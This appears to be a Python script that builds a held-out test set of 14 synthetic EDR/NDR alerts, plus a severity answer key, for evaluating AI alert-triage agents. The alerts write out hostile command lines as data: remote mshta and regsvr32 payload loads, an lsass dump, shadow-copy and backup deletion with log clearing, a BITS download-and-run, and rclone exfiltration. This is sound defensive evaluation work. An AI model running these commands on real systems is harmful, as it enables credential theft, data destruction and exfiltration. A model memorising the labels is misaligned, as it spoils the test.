"""Held-out evaluation set (14 alerts), created AFTER the severity-policy fix, never used to develop it.

The original 15 alerts (eval/alerts) were used to diagnose the over-escalation and design
severity policy v2, so they are now the development set. These alerts are new: different
hosts, indicators and attack variants (mshta, regsvr32 scriptlets, BITS jobs, DNS tunneling,
cloud-storage exfiltration, process hollowing, masquerading lsass.exe) plus benign cases.

Labels follow the written policy in triage_agents/severity_policy.py and were committed before
either system (v1 or v2) was run on this set. Some alerts deliberately probe the policy's edges:
H02 matches a past *authorized* pentest tool but on a different host (still credential theft),
and H10/H11 match past false positives (should be de-escalated, not capped).

Usage:  uv run python eval/heldout/make_alerts.py
"""

from __future__ import annotations

import json
import random
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))  # reuse the helpers from eval/make_alerts.py

from make_alerts import SYS32, conn, dns, explorer, fake_hash, proc, ps_enc, timer  # noqa: E402

from triage_agents.schemas import AlertBundle  # noqa: E402

OUT = HERE / "alerts"
PS = SYS32 + r"\WindowsPowerShell\v1.0\powershell.exe"


def h01():
    u = "CORP\\swong"
    return {
        "alert_id": "HOLD-01", "title": "Outlook launched mshta with a remote URL", "source": "EDR", "host": "WS-PRC-07",
        "description": "mshta.exe started as a child of OUTLOOK.EXE.",
        "process_events": [
            explorer(u),
            proc(30, 3200, 2000, r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", "OUTLOOK.EXE", u),
            proc(95, 3260, 3200, SYS32 + r"\mshta.exe", "mshta.exe http://198.51.100.150/inv_view.hta", u),
        ],
        "network_connections": [conn(96, 3260, "198.51.100.150", 80, 300, 18_000), conn(99, 3260, "198.51.100.150", 80, 280, 4_000)],
    }


def h02():
    u = "CORP\\bjones"
    return {
        "alert_id": "HOLD-02", "title": "procdump targeted lsass.exe", "source": "EDR", "host": "WS-FIN-30",
        "description": "A process memory dump of lsass.exe was written to a public folder.",
        "process_events": [
            explorer(u),
            proc(12, 5500, 2000, SYS32 + r"\cmd.exe", "cmd.exe", u),
            proc(40, 5510, 5500, r"C:\Users\Public\procdump64.exe",
                 r"procdump64.exe -accepteula -ma lsass.exe C:\Users\Public\o.dmp", u),
        ],
    }


def h03():
    rng = random.Random(303)
    u = "CORP\\lgarcia"
    return {
        "alert_id": "HOLD-03", "title": "regsvr32 loaded a remote scriptlet; new process beacons", "source": "NDR+EDR",
        "host": "WS-MKT-15", "description": "Scriptlet execution followed by periodic HTTPS and command execution.",
        "process_events": [
            explorer(u),
            proc(20, 4700, 2000, SYS32 + r"\regsvr32.exe", "regsvr32.exe /s /n /u /i:http://198.51.100.160/x.sct scrobj.dll", u),
            proc(26, 4710, 4700, r"C:\Users\Public\svcupd.exe", r"C:\Users\Public\svcupd.exe", u),
            proc(400, 4720, 4710, SYS32 + r"\cmd.exe", "cmd.exe /c whoami", u),
            proc(450, 4730, 4710, SYS32 + r"\cmd.exe", "cmd.exe /c net user /domain", u),
            proc(520, 4740, 4710, SYS32 + r"\cmd.exe", "cmd.exe /c ipconfig /all", u),
        ],
        "network_connections": [conn(t, 4710, "198.51.100.160", 443, 350 + rng.randint(0, 30), 220)
                                for t in timer(rng, 30, 18, 90, 5)],
    }


def h04():
    u = "CORP\\svc-backup"
    return {
        "alert_id": "HOLD-04", "title": "Backup catalog and shadow copies deleted; System log cleared", "source": "EDR",
        "host": "SRV-APP-03", "description": "Three recovery-related commands within a minute.",
        "process_events": [
            proc(0, 900, 700, SYS32 + r"\services.exe", "services.exe", "NT AUTHORITY\\SYSTEM"),
            proc(5, 6100, 900, SYS32 + r"\cmd.exe", r"cmd.exe /c C:\Windows\Temp\c.bat", u),
            proc(20, 6110, 6100, SYS32 + r"\wbem\WMIC.exe", "wmic shadowcopy delete", u),
            proc(35, 6120, 6100, SYS32 + r"\wbadmin.exe", "wbadmin delete catalog -quiet", u),
            proc(50, 6130, 6100, SYS32 + r"\wevtutil.exe", "wevtutil cl System", u),
        ],
    }


def h05():
    u = "CORP\\ochen"
    return {
        "alert_id": "HOLD-05", "title": "BITS transfer to ProgramData followed by execution and a scheduled task",
        "source": "EDR", "host": "WS-OPS-22", "description": "bitsadmin downloaded an executable that then ran.",
        "process_events": [
            explorer(u),
            proc(10, 7300, 2000, SYS32 + r"\cmd.exe", "cmd.exe", u),
            proc(20, 7310, 7300, SYS32 + r"\bitsadmin.exe",
                 r"bitsadmin /transfer upd /download /priority high http://203.0.113.140/up.exe C:\ProgramData\up.exe", u),
            proc(60, 7320, 7300, r"C:\ProgramData\up.exe", r"C:\ProgramData\up.exe", u),
            proc(70, 7330, 7300, SYS32 + r"\schtasks.exe",
                 r"schtasks /create /tn Updater /tr C:\ProgramData\up.exe /sc daily /f", u),
        ],
        "network_connections": [conn(21, 7310, "203.0.113.140", 80, 400, 250_000)],
    }


def h06():
    rng = random.Random(606)
    u = "CORP\\pmiller"
    queries = [dns(10 + 4 * i, "".join(rng.choice("0123456789abcdef") for _ in range(48)) + ".t.data-sync.example",
                   ["203.0.113.199"]) for i in range(12)]
    return {
        "alert_id": "HOLD-06", "title": "Unusually long DNS queries to one domain", "source": "DNS sensor",
        "host": "WS-ENG-44", "description": "Many long, hex-looking subdomains of the same domain.",
        "process_events": [explorer(u), proc(5, 8800, 2000, r"C:\Users\Public\netsvc.exe", r"C:\Users\Public\netsvc.exe", u)],
        "dns_queries": queries,
    }


def h07():
    return {
        "alert_id": "HOLD-07", "title": "Unsigned DLL with packed section and process-hollowing imports", "source": "EDR",
        "host": "WS-HR-19", "description": "Static metadata collected when the DLL was written to disk.",
        "file": {"file_name": "msvcp_upd.dll", "sha256": fake_hash("hold-07"), "size_bytes": 212_992,
                 "file_type": "PE32+ executable (DLL)", "signed": False,
                 "imports": {"KERNEL32.dll": ["CreateProcessW", "WriteProcessMemory", "SetThreadContext",
                                              "GetThreadContext", "ResumeThread", "VirtualAllocEx"],
                             "ntdll.dll": ["NtUnmapViewOfSection"]},
                 "sections": [{"name": ".text", "virtual_size": 53_248, "raw_size": 53_248, "entropy": 6.1},
                              {"name": ".packed", "virtual_size": 147_456, "raw_size": 147_456, "entropy": 7.95},
                              {"name": ".reloc", "virtual_size": 4_096, "raw_size": 4_096, "entropy": 2.2}],
                 "strings": ["svchost.exe"]},
    }


def h08():
    u = "CORP\\jkim"
    script = r"Get-ChildItem $env:USERPROFILE\Documents -Recurse | Out-File C:\Users\Public\list.txt"
    return {
        "alert_id": "HOLD-08", "title": "Hidden encoded PowerShell launched by the user", "source": "EDR",
        "host": "WS-LEG-11", "description": "Encoded command line; no network activity observed.",
        "process_events": [explorer(u), proc(15, 9100, 2000, PS, f"powershell.exe -nop -w hidden -enc {ps_enc(script)}", u)],
    }


def h09():
    return {
        "alert_id": "HOLD-09", "title": "PowerShell with execution-policy bypass from a management agent", "source": "EDR",
        "host": "WS-ACC-31", "description": "Script run from an IT file share by the endpoint management agent.",
        "process_events": [
            proc(0, 800, 700, SYS32 + r"\services.exe", "services.exe", "NT AUTHORITY\\SYSTEM"),
            proc(4, 2600, 800, r"C:\Windows\CCM\CcmExec.exe", r"C:\Windows\CCM\CcmExec.exe", "NT AUTHORITY\\SYSTEM"),
            proc(60, 2610, 2600, PS, r"powershell.exe -ExecutionPolicy Bypass -File \\fs01\it$\inventory\inventory.ps1",
                 "NT AUTHORITY\\SYSTEM"),
        ],
    }


def h10():
    rng = random.Random(1010_1)
    return {
        "alert_id": "HOLD-10", "title": "Regular HTTPS polling to an external host", "source": "NDR", "host": "WS-OPS-40",
        "description": "Same destination contacted at a fixed interval.",
        "process_events": [proc(0, 1200, 700, SYS32 + r"\svchost.exe", "svchost.exe -k netsvcs -p", "NT AUTHORITY\\SYSTEM")],
        "network_connections": [conn(t, 1200, "192.0.2.10", 443, 700 + rng.randint(0, 40), 2_000, "update.os-vendor.example")
                                for t in timer(rng, 30, 10, 600, 2)],
        "dns_queries": [dns(29, "update.os-vendor.example", ["192.0.2.10"])],
    }


def h11():
    return {
        "alert_id": "HOLD-11", "title": "Updater executable with a high-entropy resource section", "source": "EDR",
        "host": "WS-ENG-07", "description": "Executable launched by a service; one section looks compressed.",
        "file": {"file_name": "vendor_updater.exe", "sha256": "6" * 64, "size_bytes": 1_310_720,
                 "file_type": "PE32+ executable (GUI)", "signed": True,
                 "imports": {"WINHTTP.dll": ["WinHttpOpen", "WinHttpConnect", "WinHttpSendRequest"],
                             "KERNEL32.dll": ["CreateProcessW", "GetProcAddress"]},
                 "sections": [{"name": ".text", "virtual_size": 393_216, "raw_size": 393_216, "entropy": 6.3},
                              {"name": ".rsrc", "virtual_size": 851_968, "raw_size": 851_968, "entropy": 7.6}],
                 "strings": ["https://updates.vendorapp.example/manifest.json"]},
        "process_events": [
            proc(0, 800, 700, SYS32 + r"\services.exe", "services.exe", "NT AUTHORITY\\SYSTEM"),
            proc(3, 3300, 800, r"C:\Program Files\VendorApp\vendor_updater.exe",
                 r'"C:\Program Files\VendorApp\vendor_updater.exe" /check', "NT AUTHORITY\\SYSTEM"),
        ],
    }


def h12():
    u = "CORP\\rlopez"
    return {
        "alert_id": "HOLD-12", "title": "Unsigned executable run from Downloads", "source": "EDR", "host": "WS-SAL-12",
        "description": "First-seen unsigned executable.",
        "file": {"file_name": "netcheck.exe", "sha256": fake_hash("hold-12"), "size_bytes": 98_304,
                 "file_type": "PE32+ executable (console)", "signed": False,
                 "imports": {"KERNEL32.dll": ["GetProcAddress", "LoadLibraryA", "ExitProcess"],
                             "WININET.dll": ["InternetOpenA", "InternetReadFile"]},
                 "sections": [{"name": ".text", "virtual_size": 49_152, "raw_size": 49_152, "entropy": 6.2},
                              {"name": ".rdata", "virtual_size": 20_480, "raw_size": 20_480, "entropy": 4.9}],
                 "strings": ["http://status.netcheck.example/ping", "Connection OK"]},
        "process_events": [explorer(u), proc(8, 6400, 2000, r"C:\Users\rlopez\Downloads\netcheck.exe",
                                             r"C:\Users\rlopez\Downloads\netcheck.exe", u)],
    }


def h13():
    u = "HR\\tbaker"
    t = 11 * 3600 + 40 * 60
    return {
        "alert_id": "HOLD-13", "title": "Renamed rclone copied an HR share to a remote", "source": "NDR+EDR",
        "host": "WS-HR-02", "description": "About 2.1 GB uploaded over HTTPS at 01:40 local time.",
        "process_events": [explorer(u), proc(t, 7700, 2000, r"C:\Users\Public\rc.exe",
                                             r"rc.exe copy C:\Shares\HR remote:archive --transfers 8", u)],
        "network_connections": [conn(t + 5 + 300 * i, 7700, "198.51.100.210", 443, 700_000_000, 50_000) for i in range(3)],
    }


def h14():
    u = "CORP\\kdavis"
    return {
        "alert_id": "HOLD-14", "title": "lsass.exe running from a user profile", "source": "EDR", "host": "WS-FIN-12",
        "description": "Process named lsass.exe outside System32 opened outbound connections.",
        "process_events": [explorer(u), proc(6, 5800, 2000, r"C:\Users\kdavis\AppData\Roaming\lsass.exe", "lsass.exe", u)],
        "network_connections": [conn(20, 5800, "203.0.113.177", 4444, 900, 300),
                                conn(95, 5800, "203.0.113.177", 4444, 1_400, 9_000),
                                conn(310, 5800, "203.0.113.177", 4444, 600, 200)],
    }


LABELS = {
    "HOLD-01": {"severity": "high", "techniques": ["T1218.005", "T1204.002"],
                "why": "Email client launched mshta with a remote HTA: strong execution, no impact shown."},
    "HOLD-02": {"severity": "critical", "techniques": ["T1003.001"],
                "why": "LSASS dumped on a finance workstation. The past authorized procdump use was on the lab host, not here."},
    "HOLD-03": {"severity": "critical", "techniques": ["T1218.010", "T1071.001", "T1033", "T1087", "T1016"],
                "why": "Scriptlet execution, a 90 s beacon, and discovery commands from the implant: hands-on activity."},
    "HOLD-04": {"severity": "critical", "techniques": ["T1490", "T1685.005"],
                "why": "Shadow copies and backup catalog deleted, System log cleared: ransomware precursors."},
    "HOLD-05": {"severity": "high", "techniques": ["T1197", "T1105", "T1053.005"],
                "why": "Payload downloaded with BITS, executed, and persisted with a scheduled task; no impact yet."},
    "HOLD-06": {"severity": "high", "techniques": ["T1071.004"],
                "why": "DNS tunneling-sized queries from a binary in a public folder."},
    "HOLD-07": {"severity": "high", "techniques": ["T1055.012", "T1027.002"],
                "why": "Packed DLL with the process-hollowing import set."},
    "HOLD-08": {"severity": "medium", "techniques": ["T1059.001", "T1027.010", "T1564.003"],
                "why": "Hidden, encoded PowerShell that only lists files: suspicious, no strong behavior."},
    "HOLD-09": {"severity": "low", "techniques": [],
                "why": "Endpoint management agent running an inventory script from the IT share."},
    "HOLD-10": {"severity": "informational", "techniques": [],
                "why": "OS update polling; matches a past false positive."},
    "HOLD-11": {"severity": "informational", "techniques": [],
                "why": "Signed vendor updater with compressed resources; hash matches a past false positive."},
    "HOLD-12": {"severity": "low", "techniques": [],
                "why": "Unsigned tool with only weak indicators (dynamic API resolution, a URL string)."},
    "HOLD-13": {"severity": "critical", "techniques": ["T1567.002"],
                "why": "~2.1 GB of HR data uploaded by renamed rclone at night: exfiltration."},
    "HOLD-14": {"severity": "high", "techniques": ["T1036.005", "T1571"],
                "why": "Fake lsass.exe in a user profile talking to an external host on port 4444."},
}

BUILDERS = [h01, h02, h03, h04, h05, h06, h07, h08, h09, h10, h11, h12, h13, h14]


def main() -> None:
    OUT.mkdir(parents=True, exist_ok=True)
    for build in BUILDERS:
        alert = build()
        AlertBundle.model_validate(alert)
        (OUT / f"{alert['alert_id']}.json").write_text(json.dumps(alert, indent=1) + "\n", encoding="utf-8", newline="\n")
    (HERE / "labels.json").write_text(json.dumps(LABELS, indent=1) + "\n", encoding="utf-8", newline="\n")
    print(f"wrote {len(BUILDERS)} held-out alerts and eval/heldout/labels.json")


if __name__ == "__main__":
    main()
